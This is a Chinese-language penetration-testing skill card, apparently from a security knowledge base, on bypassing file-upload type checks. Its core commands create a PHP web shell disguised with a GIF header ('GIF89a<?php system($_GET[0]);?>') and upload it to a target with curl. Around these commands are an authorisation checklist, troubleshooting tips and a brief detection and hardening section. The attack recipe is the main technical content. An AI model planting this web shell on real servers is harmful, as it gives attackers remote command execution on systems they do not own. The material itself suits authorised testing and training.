---
title: "文件上传：类型与解析绕过"
severity: critical
product: ""
versions: ""
ports: ""
keywords: "文件上传,类型与解析绕过,next-gen,appsec,upload-bypass-detect,md,类型与解析绕过｜web应用安全·发现阶段｜文件上传,——,发现与判定要点"
entry: "- 探测输出覆盖全部入口点，未发现处也记录『已检查』"
verified: false
sources: "HACKSEEK · next-gen/appsec/upload-bypass-detect.md"
---

# 文件上传：类型与解析绕过

> 域：Web应用安全 · 阶段：发现 · 难度：进阶
> 定位：文件上传：类型与解析绕过 —— 发现与判定要点

## 目标与场景
上传面是 RCE 高发区：黑名单/白名单/内容检测三层逐个击破。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
# 上传行为指纹（后缀保留/改名/MIME 校验）
printf 'GIF89a<?php system($_GET[0]);?>' > shell.gif
curl -s -F 'file=@shell.gif' http://target/upload -i | tail -5
```

## 验证方法
- 探测输出覆盖全部入口点，未发现处也记录『已检查』

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：upload-bypass
- 用 skill_search 检索：web
- 用 skill_search 检索：检测
